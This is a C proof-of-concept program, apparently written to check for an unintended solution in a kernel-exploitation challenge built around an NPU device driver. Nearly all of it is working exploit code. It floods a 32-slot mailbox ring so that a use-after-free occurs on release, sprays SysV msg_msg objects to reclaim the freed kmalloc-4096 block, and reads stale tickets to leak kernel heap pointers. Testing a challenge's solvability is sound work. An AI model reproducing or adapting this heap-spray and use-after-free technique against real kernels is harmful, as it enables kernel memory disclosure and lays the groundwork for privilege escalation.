/*
 * cheese.c - unintended-solution probe (NOT shipped).
 *
 * Thesis: Bug 2 (the UAF) is reachable with a completely HONEST coprocessor,
 * i.e. without solving Bug 1 at all.
 *
 * Mechanism:
 *   1. npu_mbox_send() has no full-ring check and MBOX_RING_SLOTS is 32, so
 *      pushing >32 PROCESS messages before the firmware drains them silently
 *      overwrites the pending ones. An overwritten PROCESS never produces a
 *      RESULT, so its frame stays undelivered forever.
 *   2. npu_release() waits only 60 ms for outstanding frames, then kfree()s
 *      the request block with those claims still pointing into it.
 *   3. claim_peek_ref() does not check the ticket's owning session, so a
 *      surviving fd can read any stale ticket.
 *
 * Proof: reclaim the freed kmalloc-4096 block with 4048-byte SysV messages and
 * read the stale tickets. Frames 0-2 overlay the msg_msg header (kernel heap
 * pointers); frames 3-7 overlay our own message data (our marker pattern).
 * Seeing either instead of the honest 42/NPU_RES_SUCCESS proves the UAF.
 */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <sys/ioctl.h>
#include <sys/ipc.h>
#include <sys/msg.h>

#include "mbox.h"
#include "npu_uapi.h"

#define NSESS   48            /* > 32/8: guarantees the 32-slot ring wraps  */
#define NSPRAY  192
#define ROUNDS  25            /* an attacker retries; so do we             */
#define MARKER  0xc0ffee00UL

static int   g_fd;            /* survivor fd: reads any ticket              */
static uint32_t tk[NSESS][NPU_MAX_ARM];

static int   nt[NSESS];

struct mbuf { long mtype; char mtext[4048]; };

static int flood(void)
{
	int fds[NSESS], i, armed = 0;

	/* Phase 1: open + ARM every session as fast as possible. Each ARM pushes
	 * 8 PROCESS messages; 48*8 = 384 >> 32 ring slots, so most are lost. */
	for (i = 0; i < NSESS; i++) {
		struct npu_run a;

		fds[i] = open(NPU_DEV_NODE, O_RDWR);
		if (fds[i] < 0) { fds[i] = -1; continue; }
		memset(&a, 0, sizeof(a));
		a.count = NPU_MAX_ARM;
		a.tickets = (uint64_t)(uintptr_t)tk[i];
		if (ioctl(fds[i], NPU_RUN, &a) == 0) { nt[i] = NPU_MAX_ARM; armed++; }
	}
	/* Phase 2: close them all. Any frame whose PROCESS was overwritten is
	 * still outstanding, so release() hits its 60 ms deadline and frees the
	 * block with live claims. */
	for (i = 0; i < NSESS; i++)
		if (fds[i] >= 0) close(fds[i]);
	return armed;
}

static int stale_tickets(uint32_t *out, int max)
{
	int i, f, n = 0;

	for (i = 0; i < NSESS && n < max; i++)
		for (f = 0; f < nt[i] && n < max; f++) {
			struct npu_result r;
			memset(&r, 0, sizeof(r));
			r.ticket = tk[i][f];
			/* EAGAIN == still NPU_RES_NONE == never delivered == stale
			 * claim into a block that release() already freed. */
			if (ioctl(g_fd, NPU_GET_RESULT, &r) && errno == EAGAIN)
				out[n++] = tk[i][f];
		}
	return n;
}

int main(void)
{
	static uint32_t stale[NSESS * NPU_MAX_ARM * 8];
	int qid[NSPRAY], ns, i, round, hits = 0, ptrs = 0, marks = 0;
	struct mbuf *mb;

	g_fd = open(NPU_DEV_NODE, O_RDWR);
	if (g_fd < 0) { printf("CHEESE: no /dev/npu\n"); return 1; }

	/* Many rounds: a single burst may lose the race, but an attacker is
	 * patient. Any round that leaves an undelivered frame on a freed block
	 * is a win for them - whether the PROCESS was dropped or the honest
	 * RESULT merely arrived after release()'s deadline. */
	ns = 0;
	for (round = 0; round < ROUNDS; round++) {
		int got, armed = flood();

		got = stale_tickets(stale + ns, (int)(sizeof(stale) / sizeof(stale[0])) - ns);
		if (got)
			printf("CHEESE: round %d: armed %d, %d stale\n", round, armed, got);
		ns += got;
		memset(nt, 0, sizeof(nt));
	}
	printf("CHEESE: %d stale tickets (undelivered frames on freed blocks)\n", ns);
	if (!ns) { printf("CHEESE: NO-DANGLE\n"); return 0; }

	/* Phase 3: reclaim the freed kmalloc-4096 blocks with msg_msg. */
	mb = malloc(sizeof(*mb));
	memset(mb, 0, sizeof(*mb));
	mb->mtype = 1;
	for (i = 0; i < (int)sizeof(mb->mtext) / 8; i++)
		((uint64_t *)mb->mtext)[i] = MARKER | ((uint64_t)i << 32);
	for (i = 0; i < NSPRAY; i++) {
		qid[i] = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
		if (qid[i] >= 0) msgsnd(qid[i], mb, sizeof(mb->mtext), 0);
	}

	/* Phase 4: read the stale tickets. Anything but 42/NPU_RES_SUCCESS is
	 * memory that now belongs to somebody else. */
	for (i = 0; i < ns; i++) {
		struct npu_result r;
		memset(&r, 0, sizeof(r));
		r.ticket = stale[i];
		if (ioctl(g_fd, NPU_GET_RESULT, &r))
			continue;
		hits++;
		if ((r.scalar & 0xffffffffUL) == MARKER || (r.status & 0xffffffffUL) == MARKER)
			marks++;
		if (r.scalar >= 0xffff000000000000ULL || r.status >= 0xffff000000000000ULL) {
			if (ptrs < 6)
				printf("CHEESE: ticket %u -> scalar=%016llx status=%016llx\n",
				       stale[i], (unsigned long long)r.scalar,
				       (unsigned long long)r.status);
			ptrs++;
		}
	}
	printf("CHEESE: %d stale reads returned data (%d kernel pointers, %d our marker)\n",
	       hits, ptrs, marks);
	for (i = 0; i < NSPRAY; i++)
		if (qid[i] >= 0) msgctl(qid[i], IPC_RMID, NULL);

	printf("CHEESE: %s\n", hits ? "UAF-WITHOUT-COPROCESSOR" : "clean");
	return 0;
}
